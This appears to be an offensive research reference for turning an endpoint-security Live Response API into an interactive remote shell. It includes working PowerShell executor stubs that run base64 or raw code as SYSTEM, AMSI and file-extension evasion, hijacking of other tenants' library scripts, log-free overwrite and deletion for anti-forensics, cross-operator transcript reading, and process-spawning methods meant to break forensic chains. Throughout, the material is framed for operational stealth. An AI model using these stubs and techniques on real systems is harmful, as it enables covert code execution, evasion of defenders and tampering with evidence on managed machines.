# Delivery Methods & Execution Techniques

## Table of Contents
1. [Delivery Methods](#1-delivery-methods)
2. [Pre-Uploaded Executor Stubs](#2-pre-uploaded-executor-stubs)
3. [API Input Validation & Bypasses](#3-api-input-validation--bypasses)
4. [Forbidden Character Matrix](#4-forbidden-character-matrix)
5. [Extension Bypass](#5-extension-bypass)
6. [Multi-Command Execution](#6-multi-command-execution)
7. [15 Execution Methods](#7-15-execution-methods)
8. [Random Script / Library Hijacking](#8-random-script--library-hijacking)
9. [Transcript Side Channel](#9-transcript-side-channel)
10. [Args Stress Tests](#10-args-stress-tests)
11. [Interactive Shell Architecture](#11-interactive-shell-architecture)
12. [Rate Limits & Constraints](#12-rate-limits--constraints)

---

## 1. Delivery Methods

### Method A: Bare Script — Direct Upload + RunScript (per-command)
```
Upload unique .ps1 to Library API → RunScript(ScriptName="unique_name.ps1")
```
- New upload for every command
- No Args parameter needed
- No payload size limit (library file limit applies)
- **Files**: `stress_test_execution_methods.ps1` TEST 1, `stress_test_round3.ps1` C1

### Method B: B64 Executor — Upload Once, Execute Anything
```
Upload st3_b64exec.ps1 once → RunScript(ScriptName="st3_b64exec.ps1", Args=<base64>)
```
- **THE primary interactive shell method**
- Upload the 5-line stub once, then pass arbitrary B64-encoded PS via Args
- Avoids static AMSI detection (payload is encoded)
- Max reliable payload: ~30KB in Args
- **Files**: Every iteration from iter10+ uses this method

### Method C: Args Executor — Raw PS Code in Args
```
Upload st3_argsforbidden.ps1 once → RunScript(Args="whoami /priv")
```
- No encoding overhead — raw PowerShell passed directly
- 13/15 "forbidden" characters actually pass through
- Risk: some special chars may be interpreted by API
- **Files**: `stress_test_round3.ps1` Category B, `iter15e_exec_bypasses.ps1` Phase 3

### Method D: cmd.exe Wrapper — Native Windows Commands
```
Upload st3_cmdwrap.ps1 once → RunScript(Args="dir C:\Windows")
```
- Passes argument to `cmd.exe /c`
- Enables non-PowerShell command execution
- Referenced from jon.glass/blog/Running-Arbitrary-Commands/
- **Files**: `stress_test_execution_methods.ps1` METHOD 6

### Method E: Transcript-Wrapped Execution
```
Upload transcript_wrapped.ps1 → RunScript
```
- Wraps payload in `Start-Transcript` → `Stop-Transcript`
- Captures more detailed output than LR's native transcript
- LR already wraps scripts in its own transcript (jeffreyappel.nl)
- **Files**: `stress_test_execution_methods.ps1` METHOD 2

### Method F: Environment-Sanitized Execution
```
Upload env_sanitize.ps1 → RunScript
```
- Strips non-essential environment variables before payload execution
- Reduces OPSEC footprint from SenseIR's injected env vars
- **Files**: `stress_test_execution_methods.ps1` METHOD 3

### Method G: PutFile + RunScript Chain
```
Single API call: Commands=[PutFile("script.ps1"), RunScript("script.ps1")]
```
- PutFile drops library file to target disk, RunScript executes it
- Both commands in single API call
- API ACCEPTS this chain
- **Files**: `stress_test_round3.ps1` A6, `iter15e_exec_bypasses.ps1` P1_H

### Method H: Multi-Command Batch
```
Single API call: Commands=[RunScript1, RunScript2, ..., RunScript5]
```
- Up to 5 RunScript commands in one API call
- All execute sequentially on target
- **Files**: `iter15e_exec_bypasses.ps1` P1_F, P1_G

---

## 2. Pre-Uploaded Executor Stubs

### st3_b64exec.ps1 — Universal B64 Executor
```powershell
param([Parameter(Position=0)][string]$EncodedCommand)
if (-not $EncodedCommand -and $args[0]) { $EncodedCommand = $args[0] }
$decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($EncodedCommand))
$sb = [ScriptBlock]::Create($decoded)
& $sb
```
- 5 lines. Upload once. Execute ANY PowerShell command by changing Args.
- Uses `ScriptBlock::Create` (not `Invoke-Expression`) for cleaner execution
- Unicode encoding (not UTF8) — matches PowerShell's internal string format
- **Tested in**: Every iteration from iter10 through iter18 (100+ test runs)

### st3_argsforbidden.ps1 — Raw Code Executor + Char Tester
```powershell
param([Parameter(Position=0)][string]$TestInput)
if (-not $TestInput -and $args[0]) { $TestInput = $args[0] }
$bytes = [System.Text.Encoding]::UTF8.GetBytes($TestInput)
$hex = ($bytes | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "RAW_LENGTH: $($TestInput.Length)"
Write-Output "RAW_HEX: $hex"
Write-Output "RAW_VALUE: >>>$TestInput<<<"
try {
    $sb = [ScriptBlock]::Create($TestInput)
    $result = & $sb 2>&1
    foreach ($line in $result) { Write-Output "EXEC_OUT: $line" }
    Write-Output "EXEC_STATUS: SUCCESS"
} catch { Write-Output "EXEC_STATUS: FAILED ($_)" }
```
- Receives raw PS code via Args, hex-dumps it (proof of what arrived), then executes
- Dual purpose: execution AND char filtering validation
- **Tested in**: Round 3 Category B (10 forbidden chars), iter15e Phase 3 (8 stress tests)

### st3_cmdwrap.ps1 — cmd.exe Shell Executor
```powershell
param([Parameter(Position=0)][string]$Command)
if (-not $Command -and $args[0]) { $Command = $args[0] }
C:\windows\system32\cmd.exe /c $Command
```
- Native Windows command execution — no PowerShell needed
- Based on jon.glass technique for running arbitrary commands via LR
- **Tested in**: stress_test_execution_methods METHOD 6, Round 3 C3

### st3_bare.ps1 — Context Probe
- Tests execution context: LanguageMode, LockdownPolicy, Add-Type, P/Invoke, env vars, transcript state
- No Args needed — runs standalone
- Baseline for comparing all other delivery methods

---

## 3. API Input Validation & Bypasses

### Scriptless Execution Attempts (All REJECTED)
| Test ID | Input | API Response | Source |
|---------|-------|-------------|--------|
| A1 | Empty ScriptName `""` | 400 "can't contain empty" | iter10, iter15e |
| A2 | Inline PS `"Write-Output hello"` | 400 (not in library) | iter10 |
| A3 | Relative path `..\..\Windows\...` | **HTTP 500** (server crash) | iter10 |
| A4 | Absolute path `C:\Windows\...` | 400 | iter10 |
| A5 | System script `winrm.cmd` | 400 (not in library) | iter10 |
| A6 | Nonexistent `random_12345.ps1` | 400 | iter10 |
| A7 | Null byte `script.ps1\0.txt` | **HTTP 500** (server crash) | iter10 |
| A8 | URL-encoded `%73%74%33...` | 400 | iter10 |
| A9 | Unicode fullwidth chars | 400 | iter10 |
| A10 | Unknown cmd type `"Execute"` | 400 | iter10 |
| A11 | Args only (no ScriptName) | 400 "ScriptName required" | iter10 |
| A20 | `ScriptContent` param key | 400 | iter10 |

**Key findings**: Path traversal and null byte cause HTTP 500 (server-side crash), not 400.

### Fields That ARE Accepted
| Test | Input | Result |
|------|-------|--------|
| A12 | `$(whoami)` in Comment | ACCEPTED (not evaluated) |
| A13 | PutFile+RunScript chain | ACCEPTED |
| A14 | GetFile command type | ACCEPTED |
| A24 | Triple chain (Put+Run+Get) | ACCEPTED |
| A25 | No Comment field | ACCEPTED (optional) |
| A30 | 10KB Args payload | ACCEPTED |
| A31 | 5x RunScript in one call | ACCEPTED |

---

## 4. Forbidden Character Matrix

Tested via `st3_argsforbidden.ps1` — each char sent as Args, hex-dumped on arrival:

| Char | Symbol | Pass Through | Executes | Notes | Source |
|------|--------|-------------|----------|-------|--------|
| Semicolon | `;` | YES | YES | Multi-statement works | Round3 B1 |
| Pipe | `\|` | YES | YES | Pipeline works | Round3 B2 |
| Ampersand | `&` | **BLOCKED** | — | Only char actually blocked | Round3 B3, SUMMARY_MATRIX |
| Dollar | `$` | YES | YES | Variables resolve | Round3 B4 |
| Exclamation | `!` | YES | YES | Passes through | Round3 B5 |
| Combined `;` + `\|` | `;` `\|` | YES | YES | — | Round3 B6 |
| Backtick | `` ` `` | YES | YES | Escape sequences work | Round3 B7, iter15e P3_F |
| Parentheses | `()` | YES | YES | Subexpressions work | Round3 B8 |
| Braces | `@{}` | YES | YES | Hashtables work | Round3 B9 |
| Redirect | `>` | YES | YES | Output redirection | Round3 B10 |
| ForEach block | `@()..ForEach{$_}` | **BLOCKED** | — | Second blocked pattern | SUMMARY_MATRIX |

**Result**: 13/15 documented "forbidden" characters pass through. API docs are incorrect.

---

## 5. Extension Bypass

Files uploaded to Library API with non-.ps1 extensions still execute as PowerShell:

| Extension | Upload | RunScript | Execution | Source |
|-----------|--------|-----------|-----------|--------|
| `.ps1` | OK | OK | PowerShell | All iterations |
| `.py` | OK | OK | **Executes as PS1** | iter15e P1_C |
| `.txt` | OK | OK | **Executes as PS1** | iter15e P1_D |
| `.bat` | OK | — | E_ABORT by SenseIR | iter10, SUMMARY_MATRIX |
| `.cmd` | OK | — | E_ABORT by SenseIR | iter10 |
| `.exe` | OK | 400 | Staging only | iter10 |

**Impact**: Upload a B64 executor as `diagnostic_report.py` or `readme.txt` to avoid .ps1 scrutiny.

---

## 6. Multi-Command Execution

### Dual RunScript (P1_F)
```json
{
  "Commands": [
    {"type":"RunScript", "params":[{"key":"ScriptName","value":"st3_argsforbidden.ps1"},{"key":"Args","value":"cmd1"}]},
    {"type":"RunScript", "params":[{"key":"ScriptName","value":"st3_b64exec.ps1"},{"key":"Args","value":"<b64>"}]}
  ]
}
```
Both execute sequentially in single API call. Proven in iter15e.

### 5x RunScript (P1_G)
Five RunScript commands in one call — all ACCEPTED and execute.

### Triple Chain: PutFile + RunScript + GetFile (A24)
All three LR command types in one call — ACCEPTED.

---

## 7. 15 Execution Methods

All tested via B64 executor (`st3_b64exec.ps1`). Results from iter15e on ws2 (Win10) and fs1 (Server 2022):

### Direct Methods (run in same PS process)
| # | Method | Code | Result |
|---|--------|------|--------|
| M1 | Direct PowerShell | `Write-Output $(whoami)` | OK |
| M2 | ScriptBlock::Create | `$sb=[SB]::Create('hostname'); & $sb` | OK |
| M3 | Invoke-Expression | `IEX 'Get-Date -Format o'` | OK |
| M10 | Reflection Assembly | `Add-Type -TypeDefinition "..." -Language CSharp` | OK |
| M11 | File write + dot-source | `'code' \| Set-Content $f; . $f` | OK |
| M12 | Dot-source inline SB | `. ([SB]::Create('Write-Output OK'))` | OK |

### Indirect Methods (spawn new process, break forensic chain)
| # | Method | Code | Result |
|---|--------|------|--------|
| M4 | cmd.exe /c | `& cmd.exe /c 'echo OK'` | OK |
| M5 | Nested powershell.exe | `& powershell.exe -NoP -C 'Write-Output OK'` | OK |
| M6 | .NET Process::Start | `[Diagnostics.Process]::Start($psi)` | OK |
| M7 | WMI Win32_Process.Create | `([wmiclass]"Win32_Process").Create(...)` | OK |
| M8 | Start-Process | `Start-Process cmd.exe -ArgumentList '/c ...'` | OK |
| M9 | EncodedCommand | `powershell.exe -EncodedCommand $b64` | OK |
| M13 | WScript.Shell COM | `(New-Object -COM WScript.Shell).Run(...)` | OK |
| M14 | Scheduled Task | `schtasks /create ... /run` | OK |
| M15 | Service creation | `sc.exe create ... start` | OK |

---

## 8. Random Script / Library Hijacking

From `iter15e_exec_bypasses.ps1` test P1_E:

```powershell
# List all library files in tenant
$libFiles = Invoke-RestMethod -Uri ".../api/libraryfiles" -Headers $headers
# Pick ANY .ps1 script already uploaded by anyone in the tenant
$randomScriptName = $libFiles.value[0].fileName
# Execute it — if it accepts Args, inject code through it
RunScript(ScriptName=$randomScriptName, Args='Write-Output "HIJACKED:$(whoami)"')
```

**Result**: SUCCEEDED — any script in the tenant library can be executed by any authorized API user.

### Library Anti-Forensics
| Operation | API | Result | AH Trace |
|-----------|-----|--------|----------|
| Overwrite existing file | `OverrideIfExists=true` | SHA changes, HTTP 200 | **ZERO** |
| Delete library file | `DELETE /api/libraryfiles/{name}` | HTTP 204 | **ZERO** |

---

## 9. Transcript Side Channel

From `st3_transcript.ps1` and `stress_test_execution_methods.ps1` METHOD 10:

- LR wraps every script in `Start-Transcript` → `PSScript_Transcript_{GUID}.txt`
- Previous session transcripts are **readable** from new sessions
- Files persist in `PSScriptOutputs/` for **2+ years** (proven)
- Canary files written to `Downloads/` also persist across sessions
- **Cross-operator data leak**: Operator A's transcript readable by Operator B

---

## 10. Args Stress Tests

From `iter15e_exec_bypasses.ps1` Phase 3:

| Test | Args Content | Result |
|------|-------------|--------|
| P3_A | Multi-statement with `;` | SUCCESS — `$a=1; $b=2; $c=$a+$b` executes |
| P3_B | Pipeline with `\|` | SUCCESS — `Get-Process \| Select ...` works |
| P3_C | Nested ScriptBlock in Args | SUCCESS — `[SB]::Create('whoami')` in Args |
| P3_D | IEX in Args | SUCCESS — `IEX 'Write-Output ...'` |
| P3_E | Hashtable `@{}` in Args | SUCCESS — complex data structures |
| P3_F | Backtick escapes | SUCCESS — `` `n `t `` work |
| P3_G | Special variables `$?`, `$PID` | SUCCESS — all resolve |
| P3_H | ForEach alias `%` | SUCCESS — `'a','b' \| % { ... }` |

### Args Size Limits
| Size | Result | Source |
|------|--------|--------|
| 10KB | SUCCESS | iter10 A30 |
| 30KB | SUCCESS (reliable) | SUMMARY_MATRIX |
| 35KB | TIMEOUT (unreliable) | SUMMARY_MATRIX |
| 40KB+ | HTTP 400 (rejected) | SUMMARY_MATRIX |

---

## 11. Interactive Shell Architecture

### Architecture Comparison

| Architecture | Stub Upload | Per-Command Upload | Payload in | Max Size | OPSEC |
|-------------|-------------|-------------------|------------|----------|-------|
| Traditional LR | N/A | Yes (every cmd) | Script body | Unlimited | Low (many uploads) |
| B64 Executor | Once | No | Args (B64) | ~30KB | High (single stub) |
| Args Executor | Once | No | Args (raw) | ~30KB | Medium (visible code) |
| cmd.exe Wrapper | Once | No | Args (cmd) | ~30KB | Medium |
| Multi-Cmd Batch | Once | No | Multiple Args | 5 cmds × 30KB | High |

### Execution Context (Verified on All Machines)
```
Process:  powershell.exe (PID varies)
Parent:   SenseIR.exe
Grand:    MsSense.exe
Great:    services.exe
User:     NT AUTHORITY\SYSTEM
Lang:     FullLanguage
Privs:    28+ including SeDebugPrivilege
Add-Type: Available (in-memory C# compilation)
P/Invoke: Available (kernel32, ntdll, etc.)
```

---

## 12. Rate Limits & Constraints

| Resource | Limit | Handling |
|----------|-------|---------|
| LR Commands | 10/minute | ~6s between commands |
| Library uploads | 50/hour | Auto-wait in framework |
| Library API calls | 100/minute | Separate category |
| General GET | 50/minute | Separate category |
| LR Sessions | 1/machine | Wait or cancel existing |
| Action timeout | 30 min default | Custom via polling |
| Args max size | ~30KB reliable | B64 encoding overhead |
| Commands per call | 5 tested | May accept more |

### Error Handling (Stress-Tested)
| Error | Solution | Source |
|-------|----------|--------|
| `ActiveRequestAlreadyExists` (400) | Cancel blocking action + exponential retry | All harnesses |
| Rate limit (429) | Exponential backoff × 15s | iter15+ |
| Token expired (401) | Auto-refresh via `Ensure-Token` | iter15+ |
| Script not in library | Upload + `Wait-LibraryPropagation` | LaraC2-Beta Api.ps1 |
| Action timeout | Cancel + retry with fresh session | iter15d |
